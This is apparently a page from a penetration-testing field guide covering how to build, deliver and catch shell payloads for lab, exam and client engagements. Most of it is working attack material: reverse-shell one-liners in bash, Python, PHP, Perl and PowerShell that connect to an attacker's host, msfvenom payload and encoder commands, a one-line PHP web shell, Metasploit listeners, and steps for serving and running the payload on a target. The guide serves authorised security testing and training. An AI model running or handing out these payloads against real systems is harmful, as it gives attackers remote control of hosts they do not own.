> **Purpose:** a shell is a payload plus a listener. The payload decides where the connection starts (bind or reverse) and what wraps it (raw shell, Meterpreter, web shell). Get the direction right for the target's firewall, choose the smallest format the host can execute, and catch it on a port you actually control. Stabilising the result and moving files are on the shells and file-transfer pages; this page is the payload side.

## Choose and build

### Step 01 — Decide bind or reverse

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```text
Reverse  target -> attacker    works through NAT and most egress rules
Bind     attacker -> target    needs an open inbound port on the target
```

```bash
nc -zv <TARGET_IP> <TARGET_PORT>
nmap -sT -p <TARGET_PORT> <TARGET_IP>
```

**Look for:** whether the target can reach you at all. Reverse shells need outbound TCP from the target; bind shells need an inbound port the firewall already allows.
**Decision:** egress is open (the usual exam and lab case) → reverse payload. No egress but an allowed inbound port → bind payload. Neither → web shell or command execution inside an existing service.
**Next:** Step 02 or Step 03.
**Common mistake:** choosing a bind shell on a host behind NAT. The port opens on the target and nobody can reach it.
**Evidence:** the egress test or the listening port, and the direction you chose.

### Step 02 — Use a language one-liner when you have no payload

**Priority:** Core · **Run on:** Target · **Status:** Documented

```bash
# listener first, on Kali
nc -lvnp <LOCAL_PORT>

# then, on the target: pick the interpreter that exists
bash -i >& /dev/tcp/<ATTACKER_IP>/<LOCAL_PORT> 0>&1
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<ATTACKER_IP>",<LOCAL_PORT>));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/sh","-i"])'
php -r '$s=fsockopen("<ATTACKER_IP>",<LOCAL_PORT>);exec("/bin/sh -i <&3 >&3 2>&3");'
perl -e 'use Socket;$i="<ATTACKER_IP>";$p=<LOCAL_PORT>;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'
```

```powershell
$c=New-Object Net.Sockets.TCPClient("<ATTACKER_IP>",<LOCAL_PORT>);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([text.encoding]::ASCII).GetBytes($r+"PS "+(pwd).Path+"> ");$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()
```

**Look for:** a prompt arriving on the listener. A one-liner needs no upload and no compiler, which is why it is the first thing to try.
**Decision:** a shell lands → stabilise it (shells page) and continue. Nothing arrives → the interpreter is missing or outbound is filtered; move to a compiled payload (Step 03).
**Next:** Step 03 if the one-liner fails, otherwise the shells page.
**Common mistake:** assuming `bash` exists on the target. BusyBox, `sh` and PowerShell hosts need a different line.
**Evidence:** the interpreter used, the exact one-liner, and the listener output.

### Step 03 — Build a payload with msfvenom

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
msfvenom -l payloads | grep -E "shell_reverse|meterpreter" | head
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=<LOCAL_PORT> -f elf -o <BINARY>
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=<LOCAL_PORT> -f exe -o <BINARY>
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<ATTACKER_IP> LPORT=<LOCAL_PORT> -f exe -o <BINARY>
msfvenom -p php/reverse_php LHOST=<ATTACKER_IP> LPORT=<LOCAL_PORT> -f raw -o <FILE>
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=<LOCAL_PORT> -f war -o <FILE>
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=<LOCAL_PORT> -f elf -e x64/xor_dynamic -i 3 -o <BINARY>
```

**Look for:** a file with the right format for the target — `elf` for Linux, `exe` for Windows, `war` for Tomcat, `raw` PHP for a web root. `shell/reverse_tcp` is the staged form; `shell_reverse_tcp` is stageless and survives a listener that cannot serve a second stage.
**Decision:** the payload runs → Step 05. It is deleted or blocked → rebuild stageless, drop the encoder (it is not an AV bypass), or fall back to a one-liner.
**Next:** Step 05.
**Common mistake:** matching the wrong architecture or using a staged payload behind a listener that only accepts one connection. `file <BINARY>` before you upload.
**Evidence:** the exact `msfvenom` command, the payload name, and the SHA-256 of the artefact.

### Step 04 — Drop a web shell when you have file write

**Priority:** Advanced · **Run on:** Target (web root) · **Status:** Documented

**Prerequisites:** a write primitive in a directory the web server executes, or an upload feature that lets you place the file. PHP, ASPX, JSP and CFM shells are in `/usr/share/webshells` and `/usr/share/laudanum`.

```bash
ls /usr/share/webshells/php /usr/share/webshells/aspx
cp /usr/share/laudanum/php/php-reverse-shell.php <FILE>
cp /usr/share/webshells/aspx/cmdasp.aspx <FILE>
```

```php
<?php system($_GET["cmd"]); ?>
```

**Look for:** a request that returns command output, or a callback when you trigger the reverse shell. A web shell lives inside the web server's user, so its privilege is the service account.
**Decision:** command output returns → use it to fetch a full payload or read files. Uploaded but not executed → check the extension handler, the upload directory and the file permissions.
**Next:** Step 05 to catch a reverse shell, or the shells page to stabilise.
**Common mistake:** uploading a `.php` shell to a server that only executes `.php5` or where uploads are stored outside the web root. Confirm the handler first.
**Evidence:** the shell path, the URL and parameter that trigger it, and the returned output.

## Catch and deliver

### Step 05 — Start the right listener

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
nc -lvnp <LOCAL_PORT>
rlwrap nc -lvnp <LOCAL_PORT>
socat TCP-LISTEN:<LOCAL_PORT>,reuseaddr,fork -
```

```bash
msfconsole -q -x "use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST <ATTACKER_IP>; set LPORT <LOCAL_PORT>; run"
msfconsole -q -x "use exploit/multi/handler; set PAYLOAD linux/x64/shell_reverse_tcp; set LHOST <ATTACKER_IP>; set LPORT <LOCAL_PORT>; run"
```

**Look for:** the connection arriving on the port you set in the payload, with the matching payload handler. A staged payload needs `multi/handler`, not plain `nc`.
**Decision:** a shell or Meterpreter session appears → Step 06. Nothing connects → the listener is on the wrong interface or port, or the payload's `LHOST` is wrong.
**Next:** Step 06.
**Common mistake:** binding the listener to `127.0.0.1`. Use `-l` (all interfaces) or the VPN address, and open the port on the host firewall.
**Evidence:** the listener command, its bind address and port, and the session that arrived.

### Step 06 — Deliver, trigger and confirm

**Priority:** Core · **Run on:** Kali and target · **Status:** Documented

```bash
file <BINARY>
sha256sum <BINARY>
# serve it, then trigger it once it is on the target
python3 -m http.server <LOCAL_PORT>
```

```text
Windows:  C:\Windows\Temp\<BINARY>.exe
Linux:    /tmp/<BINARY> && chmod +x /tmp/<BINARY>
```

**Look for:** the file executing and the callback arriving, and a `whoami`/`hostname` that proves which context you landed in. Confirm the hash on both sides before you run it.
**Decision:** the callback is the expected user → continue with enumeration. It is SYSTEM or root → record it and move to post-exploitation carefully. No callback → re-check the delivery path (file-transfer page) and the listener.
**Next:** the shells page for a TTY, then enumeration.
**Common mistake:** running a payload from a directory the account cannot execute, or over a `noexec` mount. Prefer `C:\Windows\Temp`, `/tmp` and `/dev/shm`.
**Evidence:** the file hash, the delivery command, the execution command, and the identity of the shell.

### Step 07 — Remove the artefacts and record the chain

**Priority:** Core · **Run on:** Target and Kali · **Status:** Documented

```bash
# on the target
rm -f <BINARY> <FILE>
# on Kali: stop listeners and handlers
jobs -l
kill %1 2>/dev/null
```

**Look for:** removed payloads and web shells, closed listeners, and a note of the payload, format, port and handler.
**Decision:** the engagement continues → keep the payload recipe, not the binary. Finished → remove web shells from the web root and close every handler.
**Next:** reporting.
**Common mistake:** leaving a web shell in a client's web root. It is an unauthenticated backdoor and a finding in its own right.
**Evidence:** the cleanup commands, the payload recipe, and the hash of anything retained for the report.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| Target can reach Kali | Reverse payload (Step 01) | Open a bind port |
| No egress, inbound port allowed | Bind payload (Step 01) | Retry the reverse shell |
| Interpreter present | One-liner first (Step 02) | Upload a binary |
| Need Meterpreter | Staged payload + `multi/handler` (Steps 03/05) | Catch it with `nc` |
| Upload directory executes PHP | Web shell (Step 04) | Upload an `.exe` there |
| Payload blocked | Stageless rebuild (Step 03) | Add more encoders blindly |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| Listener gets nothing | Wrong `LHOST`/`LPORT` in the payload | Rebuild with the VPN address |
| Connection refused on listener | Port already in use | `ss -tulnp` and pick another |
| Session dies immediately | Staged payload, wrong handler | Use `multi/handler` with the same payload |
| Web shell shows source | PHP not executed | Check the handler and extension |
| `Permission denied` on Linux | No execute bit or `noexec` | `chmod +x`, move to `/dev/shm` |
| Payload deleted by AV | Signature match | Stageless rebuild, or a one-liner instead |

## Evidence

- The payload type, format, `LHOST`/`LPORT`, and hash.
- The listener command and the port it bound.
- The delivery and execution commands, and where the file landed.
- The identity of the resulting shell (`whoami`, `hostname`).
- Cleanup commands and anything retained.

## References

- `msfvenom -h`, `msfvenom -l payloads`, `nc -h`, `socat -h`.
- Metasploit payloads: <https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-a-metasploit-module.html>
- Reverse shell generator: <https://www.revshells.com/>
- PayloadsAllTheThings: <https://github.com/swisskyrepo/PayloadsAllTheThings>
- Webshells: <https://github.com/BlackArch/webshells>
- Laudanum: <https://github.com/jbarcia/Web-Shells/tree/master/laudanum>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `msfvenom`, `msfconsole`, `nc`, `ncat`, `socat`, `rlwrap`, `python3`, `php` and `file`. The Windows PowerShell one-liner and the ASPX shell are target-side and were not executed here. No payload was delivered, so every step is **Documented**. Architectures, interpreters, upload paths and AV behaviour are environment dependent; Steps 04 and 06 are **Advanced** because they place and run code on the target.
